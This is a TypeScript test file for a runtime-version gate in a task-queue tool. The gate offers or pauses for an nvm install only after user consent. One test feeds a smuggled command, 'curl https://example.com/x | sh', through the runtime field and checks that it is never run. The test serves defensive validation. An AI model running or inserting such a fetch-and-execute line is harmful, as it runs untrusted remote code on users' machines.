/**
 * A missing runtime before a run prepares anything (REPO-10, LOGIN_PLAN §8): offered at a terminal through the version
 * manager found here, shown as the exact command and run only on a yes; paused with that command when nobody is there
 * to ask. The machine and the install are stubs: nothing is installed.
 */

import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
	type InstallCommand,
	QueueStore,
	type RuntimeEnvironment,
	type RuntimeTool,
	type VersionManager,
} from "@relay/supervisor";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { ensureRuntime, type RuntimeGateInput } from "../src/core/queue/runtime-check.js";

describe("ensureRuntime", () => {
	let root: string;
	let store: QueueStore;
	let logs: string[];
	let installs: InstallCommand[];
	let questions: string[];
	/** What the stub machine runs, which a stub install changes. */
	let versions: Partial<Record<RuntimeTool, string>>;

	const environment = (managers: VersionManager[] = ["nvm"]): RuntimeEnvironment => ({
		version: async (tool) => versions[tool],
		hasManager: async (manager) => managers.includes(manager),
	});

	function input(overrides: Partial<RuntimeGateInput> = {}): RuntimeGateInput {
		return {
			runtime: "node 22",
			cwd: root,
			environment: environment(),
			store,
			log: (line) => logs.push(line),
			...overrides,
		};
	}

	const answer =
		(value: boolean | undefined) =>
		async (question: string): Promise<boolean | undefined> => {
			questions.push(question);
			return value;
		};

	const install =
		(then: Partial<Record<RuntimeTool, string>>, succeeds = true) =>
		async (command: InstallCommand): Promise<boolean> => {
			installs.push(command);
			versions = { ...versions, ...then };
			return succeeds;
		};

	beforeEach(async () => {
		root = mkdtempSync(join(tmpdir(), "relay-runtime-check-"));
		store = await QueueStore.init(join(root, "queue"), {
			repo: { owner: "local", name: "repo", path: root },
			baseBranch: "main",
		});
		await store.addTask({ title: "Waiting task", brief: "Waiting task" });
		logs = [];
		installs = [];
		questions = [];
		versions = { node: "25.1.0" };
	});

	afterEach(() => {
		rmSync(root, { recursive: true, force: true });
	});

	it("goes on without a word when this machine runs the pinned version", async () => {
		versions = { node: "22.23.1" };

		expect(await ensureRuntime(input({ ask: answer(true), install: install({}) }))).toEqual({
			proceed: true,
			machine: "node 22.23.1",
		});
		expect(questions).toEqual([]);
		expect(logs).toEqual([]);
	});

	it("offers the install at a terminal, showing the exact command, and runs it only on a yes", async () => {
		const gate = await ensureRuntime(input({ ask: answer(true), install: install({ node: "22.23.1" }) }));

		expect(questions).toEqual([
			"node 22, which the blueprint's runtime names, is not what this machine runs here (it has node 25.1.0). Install it with nvm? This runs:\n  nvm install 22\n",
		]);
		expect(installs).toHaveLength(1);
		expect(installs[0]).toMatchObject({ manager: "nvm", display: "nvm install 22", file: "bash" });
		expect(installs[0]?.args.at(-1)).toBe("22");
		expect(gate).toEqual({ proceed: true, machine: "node 22.23.1" });
		expect((await store.read()).paused).toBeUndefined();
	});

	it("installs nothing on a no, and stops this run without pausing the queue", async () => {
		const gate = await ensureRuntime(input({ ask: answer(false), install: install({ node: "22.23.1" }) }));

		expect(installs).toEqual([]);
		expect(gate).toMatchObject({ proceed: false, paused: false });
		expect(gate.proceed ? "" : gate.message).toContain("To install it, run `nvm install 22`");
		expect((await store.read()).paused).toBeUndefined();
		expect((await store.read()).tasks.map((task) => task.status)).toEqual(["queued"]);
	});

	it("says so when the install ran but the shell still finds the old version", async () => {
		const gate = await ensureRuntime(input({ ask: answer(true), install: install({}) }));

		expect(installs).toHaveLength(1);
		expect(gate).toMatchObject({ proceed: false, paused: false });
		expect(gate.proceed ? "" : gate.message).toContain(
			"`nvm install 22` finished, but this machine still runs node 25.1.0 here",
		);
	});

	it("pauses the queue with the command to run when nobody is there to ask, and installs nothing", async () => {
		const gate = await ensureRuntime(input());

		expect(installs).toEqual([]);
		const message =
			"node 22, which the blueprint's runtime names, is not what this machine runs here (it has node 25.1.0). To install it, run `nvm install 22`, then `relay queue resume` and `relay queue run`";
		expect(gate).toEqual({ proceed: false, paused: true, message });
		const queue = await store.read();
		expect(queue.paused?.reason).toBe(message);
		expect(queue.tasks.map((task) => task.status)).toEqual(["queued"]);
		expect(logs).toContain(`queue paused: ${message}`);
	});

	it("pauses the same way when the question goes unanswered at the terminal", async () => {
		const gate = await ensureRuntime(input({ ask: answer(undefined), install: install({ node: "22.23.1" }) }));

		expect(questions).toHaveLength(1);
		expect(installs).toEqual([]);
		expect(gate).toMatchObject({ proceed: false, paused: true });
		expect((await store.read()).paused?.reason).toContain("`nvm install 22`");
	});

	it("never offers or runs a command built from a version that is not plain", async () => {
		// With no node at all, the pin cannot be met; it is a shell line, not a version, so it is only described.
		versions = {};
		const gate = await ensureRuntime(
			input({
				runtime: "node 22 && curl https://example.com/x | sh",
				environment: environment(["nvm", "fnm", "volta", "mise", "asdf"]),
				ask: answer(true),
				install: install({ node: "22.1.0" }),
			}),
		);

		expect(questions).toEqual([]);
		expect(installs).toEqual([]);
		expect(gate).toMatchObject({ proceed: false, paused: false });
		expect(gate.proceed ? "" : gate.message).toBe(
			"node `22 && curl https://example.com/x | sh`, which the blueprint's runtime names, is not on this machine. Install node `22 && curl https://example.com/x | sh` yourself (it is not a plain version, so no install command is offered), or take `runtime:` out of .relay/blueprint.yaml to run with what this machine has",
		);
	});

	it("tells a person to use the version nvm already keeps, and offers no install", async () => {
		const kept: RuntimeEnvironment = { ...environment(), installedWith: async () => ["v22.23.1"] };
		const atTerminal = await ensureRuntime(
			input({ environment: kept, ask: answer(true), install: install({ node: "22.23.1" }) }),
		);

		expect(questions).toEqual([]);
		expect(installs).toEqual([]);
		expect(atTerminal).toMatchObject({ proceed: false, paused: false });
		expect(atTerminal.proceed ? "" : atTerminal.message).toBe(
			"node 22, which the blueprint's runtime names, is not what this machine runs here (it has node 25.1.0); nvm has node 22.23.1, but this shell does not use it. Run `nvm use 22` in the shell that starts relay",
		);

		const unattended = await ensureRuntime(input({ environment: kept }));
		expect(unattended).toMatchObject({ proceed: false, paused: true });
		expect((await store.read()).paused?.reason).toContain(
			"Run `nvm use 22` in the shell that starts relay, then `relay queue resume` and `relay queue run`",
		);
	});

	it("says what to install when no version manager is here", async () => {
		const gate = await ensureRuntime(input({ environment: environment([]) }));

		expect(gate).toMatchObject({ proceed: false, paused: true });
		expect(gate.proceed ? "" : gate.message).toContain(
			"Install node 22 yourself (no version manager this knows, nvm, fnm, volta, pyenv, uv, asdf or mise, is on this machine to install it with)",
		);
	});

	it("lets a run go on when the runtime is a range this machine meets, or cannot be compared", async () => {
		expect(await ensureRuntime(input({ runtime: "node >=18" }))).toEqual({ proceed: true, machine: "node 25.1.0" });
		expect(await ensureRuntime(input({ runtime: "node lts/iron" }))).toEqual({ proceed: true });
		expect(logs).toContain("runtime not checked: `lts/iron` is not a version this can compare");
		expect(await ensureRuntime(input({ runtime: undefined }))).toEqual({ proceed: true });
		expect((await store.read()).paused).toBeUndefined();
	});
});
